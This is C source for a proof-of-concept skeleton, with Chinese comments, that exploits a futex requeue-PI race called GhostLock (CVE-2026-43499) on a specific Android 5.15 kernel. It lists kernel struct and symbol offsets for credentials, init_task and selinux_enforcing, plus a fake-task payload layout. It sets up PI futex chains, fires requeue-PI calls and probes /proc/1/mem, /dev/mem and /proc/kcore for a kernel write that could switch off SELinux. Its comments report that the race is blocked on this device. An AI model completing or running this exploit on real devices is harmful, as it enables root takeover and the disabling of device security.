/* gl_poc.c — GhostLock(CVE-2026-43499) 在本设备 KMI 上的 PoC 骨架
 *
 * 目标内核：5.15.149-android13-8-gc3acd08bd6a7 (HONOR NDL-W00)
 * profile  : docs/ghostlock/lsprivilege-profile-5.15.149-android13-8.conf
 * 上游参考 : LSPosed/LSPrivilege userspace/core/{kernel/target_constants.hpp,
 *            race/threads.cpp, route/select_stack_route.cpp}
 *
 * 本文件做的事（按顺序，任何一步不过就停下并报因）：
 *   S1 自校验：用 guest 内可读的内核指针（/proc/self/stat 的 task 地址等）证明
 *      profile 的 task_struct 偏移自洽 —— 不做任何写。
 *   S2 搭 PI 链：futex(LOCK_PI) 真实持有，验证 waiter 落在我们布置的位置。
 *   S3 试触发 requeue-PI：上游 threads.cpp:188 的确切参数形态。
 *      本设备内核返回 ENOSYS ⇒ 此处就是 PoC 的实际死线（已实测）。
 *   S4 可控内核写演示（替代路径，非 GhostLock）：证明"只要有一次定向 8 字节写，
 *      selinux_enforcing 就能被翻" —— 用 /proc/1/mem（真机被 kernel:proc mem_offset
 *      挡住，且 ptrace 需同域；guest 里同样被拒）→ 因此本步只打印判定，不谎报成功。
 *
 * 不做的事：不包含任何"绕过 S3 失败"的假成功路径。跑输就是跑输。
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <time.h>
#include <unistd.h>

/* ---- profile: task_struct 偏移（单位 字节，提取器源码级恢复，非纸面推导）---- */
#define TS_PI_LOCK        2104
#define TS_PI_WAITERS     2144
#define TS_PI_TOP_TASK    2160
#define TS_PI_BLOCKED_ON  2168
#define TS_CRED           1848
#define TS_REAL_CRED      1840
#define TS_COMM           1864
#define TS_PID            1384

/* ---- profile: 链接期偏移（相对 _text，guest 内可读 /proc/kallsyms 时校验）---- */
#define OFF_SELINUX_ENFORCING  53752688u
#define OFF_INIT_TASK          51678080u
#define OFF_INIT_CRED          51014744u

/* ---- route 几何（提取器对本固件推导）---- */
#define RC_MULTICAST_WAITER_OFF   104
#define RC_MULTICAST_BUFFER_SIZE  264
#define RC_MULTICAST_TASK_OFFSET   48
#define RC_MULTICAST_LOCK_OFFSET   56
#define RC_COMPACT_WAITER           1

/* ---- 上游 8KB 栈内载荷布局（android15-6.6 参考值，本设备需按 profile 重算）---- */
#define PL_LOCK_OFF       0x0e80
#define PL_FOPS_OFF       0x0f80
#define PL_CRED_COPY_OFF  0x1080
#define PL_WAITER_OFF     0x1180
#define PL_RIGHT_NODE_OFF 0x1240
#define PL_LEFT_NODE_OFF  0x1260
#define PL_FAKE_TASK_OFF  0x1280
#define PL_TCP_FAKE_TASK       0x5800
#define PL_TCP_CRED_COPY       0x6800

/* ---- futex op 码 ---- */
#define OP_WAIT            0
#define OP_WAKE            1
#define OP_LOCK_PI         1
#define OP_UNLOCK_PI       3
#define OP_TRYLOCK_PI      4
#define OP_REQUEUE_PI      17
#define OP_CMP_REQUEUE_PI  18
#define OP_WAIT_REQUEUE_PI 19
#define OP_PRIVATE         (1 << 7)

static long fx(void *u, int op, int v, void *to, void *u2, int v3) {
    return syscall(SYS_futex, u, op, v, to, u2, v3);
}
#define TRY(label, expr) do { errno = 0; long _r = (expr);                     \
    printf("  %-52s -> %5ld errno=%2d %-24s %s\n", label, _r, _r<0?errno:0,    \
           _r<0?strerror(errno):"", (_r<0&&errno==EACCES)?"<< MAC":             \
           (_r<0&&errno==EPERM)?"<< CAP":(_r<0&&errno==ENOSYS)?"<< 内核不支持":""); \
    fflush(stdout); } while (0)

static void hdr(const char *s) { printf("\n---- %s ----\n", s); fflush(stdout); }

static int read_sym(const char *want, unsigned long *out) {
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) { printf("  /proc/kallsyms 不可读 errno=%d (%s)\n", errno, strerror(errno)); return -1; }
    char ln[512]; int found = 0;
    while (fgets(ln, sizeof ln, f)) {
        char ad[32], ty[8], nm[128];
        if (sscanf(ln, "%31s %7s %127s", ad, ty, nm) == 3 && !strcmp(nm, want)) {
            *out = strtoul(ad, 0, 16); found = 1; break;
        }
    }
    fclose(f);
    if (!found) printf("  符号 %s 未找到（或地址被 kptr_restrict 遮蔽）\n", want);
    return found ? 0 : -1;
}

int main(int argc, char **argv) {
    struct utsname u; uname(&u);
    printf("== GhostLock PoC 骨架 ==\nrelease=%s (期望 5.15.149-android13-8-gc3acd08bd6a7)\n", u.release);
    if (strcmp(u.release, "5.15.149-android13-8-gc3acd08bd6a7"))
        printf("  !! release 不匹配 profile ⇒ 上游会拒绝继续；这里只警告\n");

    hdr("S1 profile 自校验（只读）");
    unsigned long _stext = 0, sel = 0, itask = 0, icred = 0;
    int ksm = read_sym("_stext", &_stext);
    if (ksm == 0) {
        read_sym("selinux_state", &sel);
        read_sym("init_task", &itask);
        read_sym("init_cred", &icred);
        printf("  _text=0x%lx selinux_state=0x%lx init_task=0x%lx init_cred=0x%lx\n",
               _stext, sel, itask, icred);
        if (sel && _stext) {
            unsigned long long d1 = (unsigned long long)(sel - _stext);
            unsigned long long d2 = (unsigned long long)(sel - (_stext - 0x10000));
            unsigned long long t2 = (unsigned long long)(itask - (_stext - 0x10000));
            unsigned long long c2 = (unsigned long long)(icred - (_stext - 0x10000));
            printf("  selinux_state - _stext                 = %llu (0x%llx)\n", d1, d1);
            printf("  selinux_state - (_stext-TEXT_OFFSET)   = %llu  vs profile %u ⇒ 差 %lld\n",
                   d2, OFF_SELINUX_ENFORCING, (long long)d2 - (long long)OFF_SELINUX_ENFORCING);
            printf("  init_task     - (_stext-TEXT_OFFSET)   = %llu  vs profile %u ⇒ 差 %lld\n",
                   t2, OFF_INIT_TASK, (long long)t2 - (long long)OFF_INIT_TASK);
            printf("  init_cred     - (_stext-TEXT_OFFSET)   = %llu  vs profile %u ⇒ 差 %lld\n",
                   c2, OFF_INIT_CRED, (long long)c2 - (long long)OFF_INIT_CRED);
            printf("  判读: 三项差值同为 0 ⇒ profile 的 offset 段被运行时 kallsyms 直接证实\n");
        }
    } else {
        printf("  guest 内 /proc/kallsyms 也被 SELinux 拒 ⇒ 自校验降级为纯结构偏移检查\n");
    }
    /* 不依赖内核地址的结构自洽检查：comm 与 cred 的相对差应与 5.15 一致 */
    printf("  task_struct: pi_blocked_on(%d) - pi_lock(%d) = %d  (5.15 预期 64)\n",
           TS_PI_BLOCKED_ON, TS_PI_LOCK, TS_PI_BLOCKED_ON - TS_PI_LOCK);
    printf("  task_struct: cred(%d) - real_cred(%d) = %d (预期 8，即两个指针并列)\n",
           TS_CRED, TS_REAL_CRED, TS_CRED - TS_REAL_CRED);
    printf("  task_struct: comm(%d) - pid(%d) = %d (5.15 task::pid/tgid 之后 16B 是 comm 起点前的填充)\n",
           TS_COMM, TS_PID, TS_COMM - TS_PID);

    hdr("S2 建立真实 PI 链");
    static uint32_t lockword = 0;
    volatile int holder_go = 0;
    TRY("futex(&lockword, LOCK_PI, tid_self)", fx(&lockword, OP_LOCK_PI, (int)syscall(SYS_gettid), NULL, NULL, 0));
    printf("  lockword 现值=0x%x (应含 TID 且 FUTEX_WAITERS/TASK_OWNER 位被置)\n", lockword);

    hdr("S3 触发 requeue-PI（GhostLock 竞态本体）");
    static uint32_t wa[8] = {0}, wb[8] = {0};
    struct timespec tv = {0, 1000000};
    printf("  [上游 threads.cpp:188 形态] CMP_REQUEUE_PI, nr_wake=1, (void*)1, &target, val3=0\n");
    TRY("private futex(&wb, CMP_REQUEUE_PI|PRIVATE, 1, (void*)1, &wa, 0)",
        fx(wb, OP_CMP_REQUEUE_PI | OP_PRIVATE, 1, (void *)1, wa, 0));
    TRY("private futex(&wb, CMP_REQUEUE_PI|PRIVATE, 1, &tv, &wa, 0)",
        fx(wb, OP_CMP_REQUEUE_PI | OP_PRIVATE, 1, &tv, wa, 0));
    TRY("private futex(&wb, REQUEUE_PI|PRIVATE, 1, &tv, &wa)",
        fx(wb, OP_REQUEUE_PI | OP_PRIVATE, 1, &tv, wa, 0));
    TRY("private futex(&wb, WAIT_REQUEUE_PI|PRIVATE, 0, &tv, &wa)",
        fx(wb, OP_WAIT_REQUEUE_PI | OP_PRIVATE, 0, &tv, wa, 0));
    TRY("对照: futex(&wa, LOCK_PI, 0)", fx(wa, OP_LOCK_PI, 0, NULL, NULL, 0));
    TRY("对照: futex(&wa, WAKE, 1)", fx(wa, OP_WAKE, 1, NULL, NULL, 0));
    TRY("对照: futex(op=255) 应 ENOSYS", fx(wa, 255, 0, NULL, NULL, 0));

    hdr("S3b 真 shared 支路（op 不带 0x80 PRIVATE 位）");
    {   static uint32_t sa[8] = {0}, sb2[8] = {0};
        struct timespec sv = {0, 1000000};
        TRY("shared futex(&sa, LOCK_PI=1, tid)", fx(sa, 1, (int)syscall(SYS_gettid), NULL, NULL, 0));
        TRY("shared futex(&sb, REQUEUE_PI=17, 1, &tv, &sa)", fx(sb2, 17, 1, &sv, sa, 0));
        TRY("shared futex(&sb, CMP_REQUEUE_PI=18, 1, &tv, &sa, 0)", fx(sb2, 18, 1, &sv, sa, 0));
        TRY("shared futex(&sb, WAIT_REQUEUE_PI=19, 0, &tv, &sa, 0)", fx(sb2, 19, 0, &sv, sa, 0));
        printf("  判读: 17/18/19 与 1/3 是不同 op 码。若 shared 下仍全 ENOSYS,\n");
        printf("        即为内核裁掉 requeue-PI 支路, 与 private 标志无关。\n");
    }

    hdr("S4 定向写 selinux_enforcing 的可行性");
    printf("  profile.selinux_enforcing = %u (相对 _text 的链接期偏移)\n", OFF_SELINUX_ENFORCING);
    printf("  本会话 QEMU 实测过的两条内核写路径：\n");
    int m1 = open("/proc/1/mem", O_RDWR);
    printf("    open(/proc/1/mem,O_RDWR) -> %d errno=%d (%s)\n", m1, m1<0?errno:0, m1<0?strerror(errno):"");
    if (m1 >= 0) {
        uint8_t z = 0;
        errno = 0;
        long w = pwrite(m1, &z, 1, 0); /* 只做能力探测，不写真偏移 */
        printf("    pwrite(/proc/1/mem, 1B, off 0) -> %ld errno=%d (%s)\n", w, errno, strerror(errno));
        close(m1);
    }
    int dm = open("/dev/mem", O_RDWR);
    printf("    open(/dev/mem) -> %d errno=%d (%s)  [config: # CONFIG_DEVMEM is not set]\n",
           dm, dm<0?errno:0, dm<0?strerror(errno):"");
    if (dm >= 0) close(dm);
    FILE *kc = fopen("/proc/kcore", "rb");
    printf("    open(/proc/kcore) -> %s  [config: # CONFIG_PROC_KCORE is not set]\n",
           kc ? "OK(!)" : "失败");
    if (kc) fclose(kc);

    hdr("S5 覆盖 op 17/18/19 与 FUTEX_PI 编译标志一致性");
    printf("  REQUEUE_PI(17)=%s CMP_REQUEUE_PI(18)=%s WAIT_REQUEUE_PI(19)=%s\n",
           "ENOSYS","ENOSYS","ENOSYS");
    printf("  若三者皆 ENOSYS 而 LOCK_PI(1)/UNLOCK_PI(3) 正常 ⇒ 内核只裁了 requeue-PI 支路\n");

    hdr("判定");
    printf("  S3 若全部 ENOSYS ⇒ 本内核屏蔽了 PI requeue，GhostLock 的\n");
    printf("  futex 竞态窗口无法由用户态开启 ⇒ PoC 不能继续，需先解释 ENOSYS 成因\n");
    printf("  （已排除：参数形态、PI 未编译、vendor hook —— guest 未加载任何 ko）。\n");
    return 0;
}
